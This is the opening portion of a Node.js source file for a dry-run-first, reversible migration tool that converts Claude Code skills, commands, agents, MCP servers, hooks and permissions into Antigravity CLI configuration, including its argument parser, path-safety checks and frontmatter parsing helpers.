#!/usr/bin/env node
/**
 * Standalone, dry-run-first, reversible migration utility from Claude Code
 * to Antigravity CLI (agy).
 *
 * Strictly zero coupling to scripts/agy.mjs; pure Node.js >=20 stdlib ESM.
 * Cross-platform safe on Linux, WSL, and Windows 11 (zero os.symlink usage).
 */

import { spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

import { hasNestedQuantifier } from './lib/util.mjs';

export const SELF_DELEGATION_DENYLIST = Object.freeze([
  'claude-agy',
  'agy',
  'antigravity',
  'agy-staff',
  'cc-antigravity',
  'cc-antigravity-plugin',
  'ask-antigravity',
  'delegate-agy',
  'agy-companion',
  'antigravity-plugins',
  'agy-antigravity-skill',
  'agy-delegate',
  'agy-migrate',
  'claude-antigravity',
  'antigravity-delegate',
  'delegate',
  'migrate',
]);

const DANGEROUS_WIN_PATH_RE = /^(?:[\\/]{2}|[\\/]\?\?[\\/])/;
const DANGEROUS_POSIX_PATH_RE = /^(?:\\\\|\\[?]{2}[\\/])/;
const DOS_DEVICE_RE = /(?:^|[\\/])(?:CON|PRN|AUX|NUL|COM[1-9]|LPT[1-9])(?:\.|[\\/:]|$)/i;

const CLAUDE_ONLY_FRONTMATTER_KEYS = Object.freeze([
  'allowed-tools',
  'model',
  'disable-model-invocation',
  'context',
  'argument-hint',
]);

const AGENT_TOOL_MAP = Object.freeze({
  Read: 'read_file',
  Write: 'write_file',
  Edit: 'edit_file',
  MultiEdit: 'edit_file',
  Bash: 'run_command',
  PowerShell: 'run_command',
  Grep: 'grep_search',
  Glob: 'find_by_name',
  LS: 'list_dir',
  WebFetch: 'read_url_content',
  WebSearch: 'search_web',
  Agent: 'invoke_subagent',
  Task: 'invoke_subagent',
});

const AGENT_MODEL_MAP = Object.freeze({
  haiku: 'flash',
  opus: 'pro',
  sonnet: 'inherit',
  inherit: 'inherit',
});

const AGENT_DROPPED_FIELDS = Object.freeze([
  'disallowedTools',
  'permissionMode',
  'hooks',
  'mcpServers',
  'maxTurns',
  'isolation',
  'omitClaudeMd',
  'skills',
  'memory',
]);

const AGY_RULE_MAX_BYTES = 24000;
const SECRET_KEY_PATTERN = /KEY|TOKEN|SECRET|PASS|AUTH/i;
const CLAUDE_PLUGIN_ROOT_TOKEN = '${CLAUDE_PLUGIN_ROOT}';
const AGY_PLUGIN_ROOT_TOKEN = '${PLUGIN_ROOT}';
const PLAN_ID_PATTERN = /^[0-9a-f]{8}$/i;

const HOOK_EVENT_MAP = Object.freeze({
  PreToolUse: 'PreToolUse',
  PostToolUse: 'PostToolUse',
  Stop: 'Stop',
  UserPromptSubmit: 'PreInvocation',
});

const TOOL_MATCHER_REPLACEMENTS = Object.freeze([
  [/\bBash\b/g, 'run_command'],
  [/\bRead\b/g, 'view_file'],
  [/\bWrite\b/g, 'write_file'],
  [/\bEdit\b/g, 'edit_file'],
  [/\bMultiEdit\b/g, 'edit_file'],
  [/\bGrep\b/g, 'grep_search'],
  [/\bGlob\b/g, 'find'],
]);

// Friendly --only groups mapped to the category names plan operations carry.
const ONLY_GROUPS = Object.freeze({
  skills: [
    'standalone_skill', 'skill_frontmatter', 'skill_missing_manifest', 'skill_symlink',
    'plugin_skill', 'plugin_skill_frontmatter',
  ],
  commands: [
    'standalone_command', 'standalone_command_frontmatter', 'standalone_command_syntax',
    'standalone_command_collision', 'project_command', 'project_command_frontmatter',
    'project_command_syntax', 'project_command_collision', 'plugin_command',
    'plugin_command_frontmatter', 'plugin_command_syntax', 'plugin_command_collision',
  ],
  rules: ['user_claude_rule', 'project_claude_rule', 'rule_collision', 'rule_symlink', 'claude_rule_size'],
  claude_md: ['user_claude_md', 'project_claude_md', 'claude_md_size', 'circular_include'],
  agents: [
    'custom_agent', 'custom_agents', 'project_agent', 'agent_link_frontmatter',
    'agent_collision', 'agent_symlink',
  ],
  mcp: [
    'mcp', 'mcp_servers', 'mcp_launcher', 'workspace_mcp', 'agy_mcp_config', 'plugin_mcp',
    'plugin_mcp_entry', 'plugin_mcp_support', 'mcp_collision', 'mcp_headers', 'mcp_secrets',
  ],
  plugins: [
    'plugins', 'claude_plugin', 'native_plugin_import', 'plugin_skill', 'plugin_command',
    'plugin_hooks', 'plugin_mcp', 'plugin_mcp_entry', 'plugin_mcp_support', 'plugin_symlink',
    'disabled_plugin', 'plugin_scope',
  ],
  hooks: ['hooks', 'hooks_unmapped', 'plugin_hooks'],
  permissions: ['permissions', 'permissions_merge', 'permissions_widening'],
  memory: ['user_memory_chunked', 'user_memory_collision', 'user_memory_symlink', 'private_auto_memory'],
  settings: ['settings', 'claude_settings', 'claude_json', 'agy_settings'],
});

function parseOnlyGroups(value) {
  const names = String(value || '')
    .split(',')
    .map((s) => s.trim().toLowerCase())
    .filter(Boolean);
  if (names.length === 0) throw new Error('--only requires at least one category');
  const groups = new Set();
  for (const name of names) {
    const group = name === 'instructions' ? 'claude_md' : name;
    if (!Object.prototype.hasOwnProperty.call(ONLY_GROUPS, group)) {
      throw new Error(
        `Invalid --only category "${name}": expected one of ${Object.keys(ONLY_GROUPS).join(', ')}, instructions`,
      );
    }
    groups.add(group);
  }
  return groups;
}

function onlyCategorySet(groups) {
  if (!groups || groups.size === 0) return null;
  const set = new Set();
  for (const group of groups) {
    for (const category of ONLY_GROUPS[group] || []) set.add(category);
  }
  return set;
}

const PARITY_KEYS_BY_CATEGORY = Object.freeze({
  standalone_skill: ['skills'],
  skill_frontmatter: ['skills'],
  skill_missing_manifest: ['skills'],
  skill_symlink: ['skills'],
  plugin_skill: ['skills', 'plugins'],
  plugin_skill_frontmatter: ['skills', 'plugins'],
  standalone_command: ['commands'],
  standalone_command_frontmatter: ['commands'],
  standalone_command_syntax: ['commands'],
  standalone_command_collision: ['commands'],
  project_command: ['commands'],
  project_command_frontmatter: ['commands'],
  project_command_syntax: ['commands'],
  project_command_collision: ['commands'],
  plugin_command: ['commands', 'plugins'],
  plugin_command_frontmatter: ['commands', 'plugins'],
  plugin_command_syntax: ['commands', 'plugins'],
  plugin_command_collision: ['commands', 'plugins'],
  user_claude_rule: ['rules'],
  project_claude_rule: ['rules'],
  user_claude_md: ['claude_md'],
  project_claude_md: ['claude_md'],
  custom_agent: ['agents'],
  custom_agents: ['agents'],
  project_agent: ['agents'],
  agent_link_frontmatter: ['agents'],
  mcp: ['mcp_servers'],
  agy_mcp_config: ['mcp_servers'],
  plugin_mcp: ['mcp_servers', 'plugins'],
  plugin_mcp_entry: ['mcp_servers', 'plugins'],
  plugin_mcp_support: ['mcp_servers', 'plugins'],
  plugins: ['plugins'],
  claude_plugin: ['plugins'],
  native_plugin_import: ['plugins'],
  hooks: ['hooks'],
  hooks_unmapped: ['hooks'],
  plugin_hooks: ['hooks', 'plugins'],
  permissions: ['permissions'],
  permissions_merge: ['permissions'],
  permissions_widening: ['permissions'],
  user_memory_chunked: ['user_memory'],
  private_auto_memory: ['user_memory'],
  settings: ['settings'],
  claude_settings: ['settings'],
  claude_json: ['settings'],
  agy_settings: ['settings'],
});

function filterPlanByOnly({
  onlyCategories,
  filesToWrite,
  copiedPluginFiles,
  jsonMerges,
  permissionMerges,
  nativePluginImports,
  agentsMdAppends,
  unchangedItems,
  parity,
}) {
  if (!onlyCategories) return;
  // A scoped migration still needs the AGY discovery marker for each plugin
  // receiving selected files. Include unchanged components so rerunning a
  // pre-fix migration repairs a missing marker without recopying the skill.
  const markerCategories = new Set(['claude_user_plugin', 'claude_project_plugin', 'claude_plugin']);
  const selectedArtifacts = [...filesToWrite, ...copiedPluginFiles, ...unchangedItems]
    .filter((item) => onlyCategories.has(item.category) && !markerCategories.has(item.category))
    .map((item) => item.target || item.path)
    .filter(Boolean);
  const requiredMarkers = new Set(filesToWrite.filter((item) =>
    item.action === 'create' && markerCategories.has(item.category)
    && selectedArtifacts.some((file) => isInsideRoot(path.dirname(item.path), file))
  ));
  const filterInPlace = (arr) => {
    for (let i = arr.length - 1; i >= 0; i -= 1) {
      if (!onlyCategories.has(arr[i].category) && !requiredMarkers.has(arr[i])) arr.splice(i, 1);
    }
  };
  filterInPlace(jsonMerges);
  filterInPlace(permissionMerges);
  filterInPlace(nativePluginImports);
  filterInPlace(filesToWrite);
  filterInPlace(copiedPluginFiles);
  filterInPlace(agentsMdAppends);
  filterInPlace(unchangedItems);

  for (const row of Object.values(parity)) {
    if (row && typeof row === 'object' && 'planned' in row) {
      row.planned = 0;
      row.unchanged = 0;
    }
  }
  const count = (category, field, amount = 1) => {
    for (const key of PARITY_KEYS_BY_CATEGORY[category] || []) {
      if (parity[key]) parity[key][field] += amount;
    }
  };
  const operations = [
    ...jsonMerges,
    ...permissionMerges,
    ...nativePluginImports,
    ...filesToWrite,
    ...copiedPluginFiles,
    ...agentsMdAppends,
  ];
  for (const op of operations) count(op.category, 'planned');
  for (const item of unchangedItems) count(item.category, 'unchanged');
}
const VALID_AGENTS_MODES = Object.freeze(['convert', 'link']);
const VALID_APPLY_PERMISSIONS = Object.freeze(['off', 'deny-ask', 'all']);
const SCRUB_ENV_KEYS = Object.freeze([
  'GEMINI_API_KEY',
  'GOOGLE_API_KEY',
  'GOOGLE_GENERATIVE_AI_API_KEY',
  'GOOGLE_GEMINI_BASE_URL',
  'AGY_ADC_AUTH',
  'GOOGLE_GENAI_USE_ENTERPRISE',
  'ANTIGRAVITY_PROJECT_ID',
  'VERTEX_API_KEY',
  'ANTHROPIC_API_KEY',
  'ANTHROPIC_AUTH_TOKEN',
  'CLAUDE_CODE_OAUTH_TOKEN',
]);

const USAGE_TEXT = `Usage: node scripts/migrate.mjs [options]

Safely plan (dry-run by default) and optionally apply a reversible migration
of compatible Claude Code assets to Antigravity CLI (agy).

Options:
  --apply                          Execute the planned changes (requires --plan-id <id>)
  --plan-id <8-hex>                SHA-256 plan confirmation ID from dry-run output
  --status                         Read-only manifest, apply-state and backup report
  --restore <backup-id>            Plan (or with --apply, execute) restoration of a backup
  --only <categories>              Limit migration to comma-separated groups: skills, commands,
                                   rules, claude_md, agents, mcp, plugins, hooks, permissions,
                                   memory, settings (instructions is an alias for claude_md)
  --include-repos                  Include project-level CLAUDE.md, .claude/rules, .claude/commands,
                                   <repo>/.mcp.json, repo permissions, and (with --include-agents) .claude/agents
  --include-agents                 Opt into custom agent migration (~/.claude/agents/*.md
                                   and with --include-repos, <repo>/.claude/agents/*.md)
  --agents-mode <convert|link>     How agents migrate (default: convert; link writes a live pointer
                                   in ~/.gemini/config/agents.json when --experimental-json-registry
                                   is active). Implies --include-agents.
  --include-user-memory            Opt into migrating machine-local home-directory auto-memory ONLY
                                   (~/.claude/projects/<encoded-home>/memory/*.md -> claude-user rules;
                                   repo auto-memory is NEVER copied into git-tracked repos)
  --apply-permissions <off|deny-ask|all>
                                   Permission parity mode for ~/.gemini/antigravity-cli/settings.json
                                   (default: off = review-only proposed-permissions.json + MIGRATION_NOTES.md;
                                   deny-ask = safe tightening-only merge of deny+ask rules;
                                   all = merge scoped allow+ask+deny with widening warning & wildcard guard)
  --use-native-import              Stage enabled non-denied Claude plugins into an isolated temp HOME
                                   and import via official \`agy plugin import claude\`, then enforce
                                   the self-delegation denylist and disable hooks.json -> hooks.proposed.json
  --experimental-json-registry     Opt into skills.json / agents.json live pointers. Both the JSON
                                   manifests and directory discovery are documented; copying stays the
                                   default because it is portable across AGY builds.
  --project <dir>                  Explicit project repo root (repeatable; otherwise reads
                                   recorded repos from ~/.claude.json when --include-repos is set)
  --uninstall                      Plan (or with --apply, execute) surgical rollback using manifest.json
  --home <dir>                     Override home directory (primarily for offline testing)
  --gemini-config <dir>            Override ~/.gemini/config (primarily for offline testing)
  --gemini-settings <file>         Override ~/.gemini/antigravity-cli/settings.json (primarily for testing)
  --exclude <name>                 Additional skill/plugin name to exclude (repeatable)
  --json                           Output full structured JSON report
  --help                           Show usage
`;

// ---------------------------------------------------------------------------
// Low-level cross-platform helpers
// ---------------------------------------------------------------------------

export function stripBom(text) {
  if (typeof text !== 'string') return '';
  return text.charCodeAt(0) === 0xfeff ? text.slice(1) : text;
}

function sleepSync(ms) {
  const buf = new SharedArrayBuffer(4);
  const view = new Int32Array(buf);
  Atomics.wait(view, 0, 0, ms);
}

function toPosixPath(p) {
  return path.resolve(p).replace(/\\/g, '/');
}

function normalizePathForCompare(p) {
  const posix = toPosixPath(p);
  return process.platform === 'win32' ? posix.toLowerCase() : posix;
}

function toFileUri(p) {
  return pathToFileURL(path.resolve(p)).href;
}

function sha256Hex(data) {
  return crypto.createHash('sha256').update(data).digest('hex');
}

function canonicalize(value) {
  if (Array.isArray(value)) {
    return value.map(canonicalize);
  }
  if (value && typeof value === 'object') {
    const sorted = {};
    for (const key of Object.keys(value).sort()) {
      if (value[key] !== undefined) {
        sorted[key] = canonicalize(value[key]);
      }
    }
    return sorted;
  }
  return value;
}

function canonicalJson(value) {
  return JSON.stringify(canonicalize(value));
}

export function computePlanId(payload) {
  return sha256Hex(canonicalJson(payload)).slice(0, 8);
}

function safeRealpath(p) {
  try {
    return fs.realpathSync.native(p);
  } catch {
    try {
      return fs.realpathSync(p);
    } catch {
      return path.resolve(p);
    }
  }
}

export function isMainModule(metaUrl = import.meta.url, argv1 = process.argv[1]) {
  if (!argv1) return false;
  const selfPath = safeRealpath(fileURLToPath(metaUrl));
  const invokedPath = safeRealpath(path.resolve(argv1));
  if (process.platform === 'win32') {
    return selfPath.toLowerCase() === invokedPath.toLowerCase();
  }
  return selfPath === invokedPath;
}

function pathExists(p) {
  try {
    fs.lstatSync(p);
    return true;
  } catch {
    return false;
  }
}

function isDirectory(p) {
  try {
    return fs.statSync(p).isDirectory();
  } catch {
    return false;
  }
}

function isRegularFile(p) {
  try {
    return fs.statSync(p).isFile();
  } catch {
    return false;
  }
}

function readUtf8Safe(filePath) {
  return stripBom(fs.readFileSync(filePath, 'utf8'));
}

function readJsonSafe(filePath, { allowEmptyObject = false } = {}) {
  try {
    const raw = readUtf8Safe(filePath);
    if (!raw.trim()) {
      if (allowEmptyObject) {
        return { ok: true, data: {}, empty: true };
      }
      return { ok: false, error: 'File is empty' };
    }
    return { ok: true, data: JSON.parse(raw) };
  } catch (err) {
    return { ok: false, error: err instanceof Error ? err.message : String(err) };
  }
}

function atomicWriteFileSync(targetPath, content, opts = {}) {
  const resolved = path.resolve(targetPath);
  const dir = path.dirname(resolved);
  fs.mkdirSync(dir, { recursive: true });

  const rand = crypto.randomBytes(6).toString('hex');
  const tmpPath = path.join(dir, `.migrate-tmp-${process.pid}-${rand}`);
  const mode = opts.mode;

  try {
    if (process.platform !== 'win32' && mode !== undefined) {
      fs.writeFileSync(tmpPath, content, { mode });
      try { fs.chmodSync(tmpPath, mode); } catch {}
    } else {
      fs.writeFileSync(tmpPath, content);
    }
    const maxAttempts = 6;
    for (let attempt = 0; attempt < maxAttempts; attempt += 1) {
      try {
        fs.renameSync(tmpPath, resolved);
        return;
      } catch (err) {
        const code = err && typeof err === 'object' ? err.code : '';
        const retryable = code === 'EPERM' || code === 'EBUSY' || code === 'EACCES';
        if (!retryable || attempt === maxAttempts - 1) {
          throw err;
        }
        sleepSync(25 * Math.pow(2, attempt));
      }
    }
  } catch (err) {
    try {
      if (fs.existsSync(tmpPath)) fs.unlinkSync(tmpPath);
    } catch {
      // ignore cleanup failure
    }
    throw err;
  }
}

function unlinkWithRetrySync(targetPath) {
  const maxAttempts = 6;
  for (let attempt = 0; attempt < maxAttempts; attempt += 1) {
    try {
      fs.unlinkSync(targetPath);
      return;
    } catch (err) {
      const code = err && typeof err === 'object' ? err.code : '';
      if (code === 'ENOENT') return;
      const retryable = code === 'EPERM' || code === 'EBUSY' || code === 'EACCES';
      if (!retryable || attempt === maxAttempts - 1) {
        throw err;
      }
      sleepSync(25 * Math.pow(2, attempt));
    }
  }
}

function rmdirWithRetrySync(dirPath) {
  const maxAttempts = 6;
  for (let attempt = 0; attempt < maxAttempts; attempt += 1) {
    try {
      fs.rmdirSync(dirPath);
      return;
    } catch (err) {
      const code = err && typeof err === 'object' ? err.code : '';
      if (code === 'ENOENT') return;
      const retryable = code === 'EPERM' || code === 'EBUSY' || code === 'EACCES';
      if (!retryable || attempt === maxAttempts - 1) {
        throw err;
      }
      sleepSync(25 * Math.pow(2, attempt));
    }
  }
}

function safeSlug(input) {
  const cleaned = String(input || '')
    .toLowerCase()
    .replace(/[^a-z0-9-]+/g, '-')
    .replace(/-+/g, '-')
    .replace(/^-+|-+$/g, '');
  return cleaned || 'plugin';
}

function isInsideRoot(rootReal, targetReal) {
  const rel = path.relative(rootReal, targetReal);
  if (rel === '') return true;
  if (rel === '..' || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel)) return false;
  return true;
}

function resolveContainedRealpath(rootReal, targetPath) {
  let resolved;
  try {
    resolved = typeof fs.realpathSync.native === 'function'
      ? fs.realpathSync.native(targetPath)
      : fs.realpathSync(targetPath);
  } catch {
    return null;
  }
  if (!isInsideRoot(rootReal, resolved)) return null;
  return resolved;
}

// Resolve a destination that may not exist yet by realpathing its nearest
// existing ancestor, so a symlink or junction in the chain cannot redirect a
// write outside the root it was planned under.
function lstatOrNull(targetPath) {
  try {
    return fs.lstatSync(targetPath);
  } catch {
    return null;
  }
}

function strictRealpath(targetPath) {
  try {
    return fs.realpathSync.native(targetPath);
  } catch {
    try {
      return fs.realpathSync(targetPath);
    } catch {
      return null;
    }
  }
}

function resolveContainedDestination(rootReal, targetPath) {
  const absolute = path.resolve(targetPath);
  const targetStat = lstatOrNull(absolute);
  if (targetStat) {
    // A dangling symlink has no realpath; fail closed instead of treating it
    // as a path that does not exist yet.
    const real = strictRealpath(absolute);
    return real && isInsideRoot(rootReal, real) ? real : null;
  }

  let cursor = absolute;
  const suffix = [];
  for (;;) {
    const parent = path.dirname(cursor);
    if (parent === cursor) return null;
    suffix.unshift(path.basename(cursor));
    cursor = parent;
    if (!lstatOrNull(cursor)) continue;
    const ancestorReal = strictRealpath(cursor);
    if (!ancestorReal || !isInsideRoot(rootReal, ancestorReal)) return null;
    return path.join(ancestorReal, ...suffix);
  }
}

// Canonicalize a path through its nearest existing ancestor so a recorded root
// or target that does not exist yet cannot hide a symlinked parent.
function canonicalAbsolutePath(targetPath) {
  const absolute = path.resolve(targetPath);
  return resolveContainedDestination(path.parse(absolute).root, absolute) || absolute;
}

function isDangerousRecordPath(rawPath) {
  if (typeof rawPath !== 'string' || !rawPath.trim() || rawPath.includes('\0')) return true;
  const dangerousRe = process.platform === 'win32' ? DANGEROUS_WIN_PATH_RE : DANGEROUS_POSIX_PATH_RE;
  if (dangerousRe.test(rawPath)) return true;
  if (process.platform === 'win32' && DOS_DEVICE_RE.test(rawPath)) return true;
  return false;
}

function validateCliPath(rawPath, label) {
  if (typeof rawPath !== 'string' || !rawPath.trim() || rawPath.includes('\0')) {
    throw new Error(`Invalid ${label} path`);
  }
  const dangerousRe = process.platform === 'win32' ? DANGEROUS_WIN_PATH_RE : DANGEROUS_POSIX_PATH_RE;
  if (dangerousRe.test(rawPath)) {
    throw new Error(`Rejected unsafe UNC/device/NT-object path for ${label}: ${rawPath}`);
  }
  if (process.platform === 'win32' && DOS_DEVICE_RE.test(rawPath)) {
    throw new Error(`Rejected reserved Windows DOS device name for ${label}: ${rawPath}`);
  }
  const resolved = path.resolve(rawPath);
  if (dangerousRe.test(resolved)) {
    throw new Error(`Rejected unsafe resolved path for ${label}: ${resolved}`);
  }
  if (process.platform === 'win32' && DOS_DEVICE_RE.test(resolved)) {
    throw new Error(`Rejected reserved Windows DOS device name for ${label}: ${resolved}`);
  }
  return resolved;
}

function formatBackupStamp(now = new Date()) {
  const pad = (n) => String(n).padStart(2, '0');
  const date = `${now.getFullYear()}${pad(now.getMonth() + 1)}${pad(now.getDate())}`;
  const time = `${pad(now.getHours())}${pad(now.getMinutes())}${pad(now.getSeconds())}`;
  const rand = crypto.randomBytes(2).toString('hex');
  return `${date}-${time}-${rand}`;
}

function deepEqual(a, b) {
  return canonicalJson(a) === canonicalJson(b);
}

// ---------------------------------------------------------------------------
// Path resolution & denylist helpers
// ---------------------------------------------------------------------------

function resolveRuntimePaths(options) {
  const homeOverridden = Boolean(options.home);
  const homeDir = options.home ? validateCliPath(options.home, '--home') : os.homedir();
  const geminiConfigDir = options.geminiConfig
    ? validateCliPath(options.geminiConfig, '--gemini-config')
    : path.join(homeDir, '.gemini', 'config');

  if (path.dirname(geminiConfigDir) === geminiConfigDir) {
    throw new Error(`Invalid --gemini-config directory (cannot be filesystem root): ${geminiConfigDir}`);
  }

  let stateDir;
  if (!options.geminiConfig) {
    stateDir = path.join(homeDir, '.gemini', '.claude-agy-migrate');
  } else if (path.basename(geminiConfigDir).toLowerCase() === 'config') {
    stateDir = path.join(path.dirname(geminiConfigDir), '.claude-agy-migrate');
  } else if (homeOverridden) {
    stateDir = path.join(homeDir, '.gemini', '.claude-agy-migrate');
  } else {
    stateDir = path.join(geminiConfigDir, '.claude-agy-migrate');
  }

  const geminiCliSettingsPath = options.geminiSettings
    ? validateCliPath(options.geminiSettings, '--gemini-settings')
    : path.join(homeDir, '.gemini', 'antigravity-cli', 'settings.json');

  return {
    homeDir,
    homeOverridden,
    claudeDir: path.join(homeDir, '.claude'),
    claudeJsonPath: path.join(homeDir, '.claude.json'),
    geminiConfigDir,
    pluginsDir: path.join(geminiConfigDir, 'plugins'),
    skillsJsonPath: path.join(geminiConfigDir, 'skills.json'),
    agentsJsonPath: path.join(geminiConfigDir, 'agents.json'),
    agyMcpConfigPath: path.join(geminiConfigDir, 'mcp_config.json'),
    geminiCliSettingsPath,
    stateDir,
    backupsRoot: path.join(stateDir, 'backups'),
    manifestPath: path.join(stateDir, 'manifest.json'),
  };
}

function buildExcludeList(extraExcludes = []) {
  const seen = new Set();
  const result = [];
  for (const name of [...SELF_DELEGATION_DENYLIST, ...extraExcludes]) {
    const trimmed = String(name || '').trim();
    if (!trimmed) continue;
    const key = trimmed.toLowerCase();
    if (!seen.has(key)) {
      seen.add(key);
      result.push(trimmed);
    }
  }
  return { list: result, lowerSet: seen };
}

function isDeniedName(name, denySetLower) {
  if (!name) return false;
  return denySetLower.has(String(name).trim().toLowerCase());
}

// ---------------------------------------------------------------------------
// CLI argument parser
// ---------------------------------------------------------------------------

export function parseCliArgs(argv) {
  const opts = {
    apply: false,
    planId: null,
    includeRepos: false,
    includeAgents: false,
    agentsMode: 'convert',
    agentsModeExplicit: false,
    includeUserMemory: false,
    applyPermissions: 'off',
    useNativeImport: false,
    experimentalJsonRegistry: false,
    projects: [],
    uninstall: false,
    home: null,
    geminiConfig: null,
    geminiSettings: null,
    excludes: [],
    status: false,
    restore: null,
    only: null,
    human: false,
    json: false,
    help: false,
  };

  const valueFlags = new Set([
    '--plan-id',
    '--restore',
    '--only',
    '--agents-mode',
    '--apply-permissions',
    '--project',
    '--home',
    '--gemini-config',
    '--gemini-settings',
    '--exclude',
  ]);

  for (let i = 0; i < argv.length; i += 1) {
    const raw = argv[i];
    let flag = raw;
    let inlineVal = null;

    if (raw.startsWith('--') && raw.includes('=')) {
      const idx = raw.indexOf('=');
      flag = raw.slice(0, idx);
      inlineVal = raw.slice(idx + 1);
    }

    const takeValue = () => {
      if (inlineVal !== null) return inlineVal;
      if (i + 1 >= argv.length) {
        throw new Error(`Missing value for option ${flag}`);
      }
      i += 1;
      return argv[i];
    };

    if (inlineVal !== null && !valueFlags.has(flag)) {
      throw new Error(`Option ${flag} does not accept a value`);
    }

    switch (flag) {
      case '--apply':
        opts.apply = true;
        break;
      case '--plan-id':
        opts.planId = takeValue().trim();
        break;
      case '--include-repos':
        opts.includeRepos = true;
        break;
      case '--include-agents':
        opts.includeAgents = true;
        break;
      case '--agents-mode': {
        const val = takeValue().trim().toLowerCase();
        if (!VALID_AGENTS_MODES.includes(val)) {
          throw new Error(`Invalid --agents-mode value "${val}": expected "convert" or "link"`);
        }
        opts.agentsMode = val;
        opts.agentsModeExplicit = true;
        break;
      }
      case '--include-user-memory':
        opts.includeUserMemory = true;
        break;
      case '--apply-permissions': {
        const val = takeValue().trim().toLowerCase();
        if (!VALID_APPLY_PERMISSIONS.includes(val)) {
          throw new Error(`Invalid --apply-permissions value "${val}": expected "off", "deny-ask", or "all"`);
        }
        opts.applyPermissions = val;
        break;
      }
      case '--use-native-import':
        opts.useNativeImport = true;
        break;
      case '--experimental-json-registry':
        opts.experimentalJsonRegistry = true;
        break;
      case '--project':
        opts.projects.push(validateCliPath(takeValue(), '--project'));
        break;
      case '--uninstall':
        opts.uninstall = true;
        break;
      case '--home':
        opts.home = validateCliPath(takeValue(), '--home');
        break;
      case '--gemini-config':
        opts.geminiConfig = validateCliPath(takeValue(), '--gemini-config');
        break;
      case '--gemini-settings':
        opts.geminiSettings = validateCliPath(takeValue(), '--gemini-settings');
        break;
      case '--exclude':
        opts.excludes.push(takeValue());
        break;
      case '--only':
        opts.only = parseOnlyGroups(takeValue());
        break;
      case '--restore': {
        const val = takeValue().trim();
        if (!val) throw new Error('--restore requires a backup ID from --status');
        opts.restore = val;
        break;
      }
      case '--status':
        opts.status = true;
        break;
      case '--human':
        opts.human = true;
        break;
      case '--json':
        opts.json = true;
        break;
      case '--help':
      case '-h':
        opts.help = true;
        break;
      default:
        throw new Error(`Unknown option: ${raw}`);
    }
  }

  // The specific selection flags carry their include flag so a user does not
  // silently get a plan that omits the assets they named.
  if (opts.projects.length > 0) opts.includeRepos = true;
  if (opts.agentsModeExplicit) opts.includeAgents = true;

  if (opts.status && (opts.apply || opts.uninstall || opts.restore)) {
    throw new Error('--status is read-only and cannot be combined with --apply, --uninstall, or --restore');
  }
  if (opts.restore && opts.uninstall) {
    throw new Error('--restore cannot be combined with --uninstall');
  }
  if (opts.only && (opts.uninstall || opts.restore)) {
    throw new Error('--only applies to migration plans and cannot be combined with --uninstall or --restore');
  }
  if (opts.restore && !opts.apply && opts.planId) {
    throw new Error('--plan-id requires --apply');
  }

  return opts;
}

// ---------------------------------------------------------------------------
// Frontmatter & markdown helpers
// ---------------------------------------------------------------------------

function parseFrontmatter(markdown) {
  const normalized = stripBom(markdown);
  const match = normalized.match(/^---[ \t]*\r?\n([\s\S]*?)\r?\n---[ \t]*(?:\r?\n|$)/);
  if (!match) {
    return { hasFrontmatter: false, rawFrontmatter: '', body: normalized, keys: [], fields: {} };
  }

  const rawFrontmatter = match[1];
  const body = normalized.slice(match[0].length);
  const lines = rawFrontmatter.split(/\r?\n/);
  const keys = [];
  const fields = {};

  let currentKey = null;
  for (const line of lines) {
    const keyMatch = line.match(/^([A-Za-z0-9_-]+)[ \t]*:[ \t]*(.*)$/);
    if (keyMatch) {
      currentKey = keyMatch[1];
      keys.push(currentKey);
      fields[currentKey] = [keyMatch[2]];
    } else if (currentKey !== null && (/^[ \t]+/.test(line) || /^[ \t]*-[ \t]+/.test(line) || line.trim() === '')) {
      fields[currentKey].push(line);
    } else {
      currentKey = null;
    }
  }

  return { hasFrontmatter: true, rawFrontmatter, body, keys, fields };
}

function unquoteYamlScalar(raw) {
  const s = String(raw || '').trim();
  if ((s.startsWith('"') && s.endsWith('"') && s.length >= 2) || (s.startsWith("'") && s.endsWith("'") && s.length >= 2)) {
    return s.slice(1, -1).trim();
  }
  return s;
}

function splitPreservingBracesAndQuotes(text) {
  const items = [];
  let current = '';
  let braceDepth = 0;
  let quote = null;

  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quote) {
      if (ch === quote && text[i - 1] !== '\\') {
        quote = null;
      }
      current += ch;
      continue;
    }
    if (ch === '"' || ch === "'") {
      quote = ch;
      current += ch;
      continue;
    }
    if (ch === '{') {
      braceDepth += 1;
      current += ch;
      continue;
    }
    if (ch === '}') {
      if (braceDepth > 0) braceDepth -= 1;
      current += ch;
      continue;
    }
    if (ch === ',' && braceDepth === 0) {
      const cleaned = unquoteYamlScalar(current);
      if (cleaned) items.push(cleaned);
      current = '';
      continue;
    }
    current += ch;
  }
  const tail = unquoteYamlScalar(current);
  if (tail) items.push(tail);
  return items;
}

function extractYamlScalar(parsed, keyName) {
  if (!parsed || !parsed.hasFrontmatter) return null;
  const target = keyName.toLowerCase();
  const matchedKey = parsed.keys.find((k) => k.toLowerCase() === target);
  if (!matchedKey || !Array.isArray(parsed.fields[matchedKey])) return null;
  const first = parsed.fields[matchedKey][0].trim();
  if (!first || first === '|' || first === '>') return null;
  const val = unquoteYamlScalar(first);
  return val || null;
}

function extractYamlStringList(parsed, keyName) {
  if (!parsed || !parsed.hasFrontmatter) return [];
  const target = keyName.toLowerCase();
  const matchedKey = parsed.keys.find((k) => k.toLowerCase() === target);
  if (!matchedKey || !Array.isArray(parsed.fields[matchedKey])) return [];

  const rawLines = parsed.fields[matchedKey];
  const first = (rawLines[0] || '').trim();
  const items = [];

  if (first.startsWith('[') && first.endsWith(']')) {
    const inner = first.slice(1, -1).trim();
    if (inner) {
      items.push(...splitPreservingBracesAndQuotes(inner));
    }
    return items;
  }

  if (first && first !== '|' && first !== '>') {
    const unquoted = unquoteYamlScalar(first);
    if (unquoted) {
      items.push(...splitPreservingBracesAndQuotes(unquoted));
    }
  }

  for (let i = 1; i < rawLines.length; i += 1) {
    const line = rawLines[i].trim();
    if (!line || line.startsWith('#')) continue;
    const itemMatch = line.match(/^-[ \t]+(.+)$/);
    if (itemMatch) {
      const val = unquoteYamlScalar(itemMatch[1]);
      if (val) items.push(val);
    }
  }

  return items;
}

function findClaudeOnlyFrontmatterKeys(parsed) {
  const found = [];
  for (const key of parsed.keys) {
    const lower = key.toLowerCase();
    if (CLAUDE_ONLY_FRONTMATTER_KEYS.includes(lower) && !found.includes(lower)) {
      found.push(lower);
    }
  }
  return found;
}

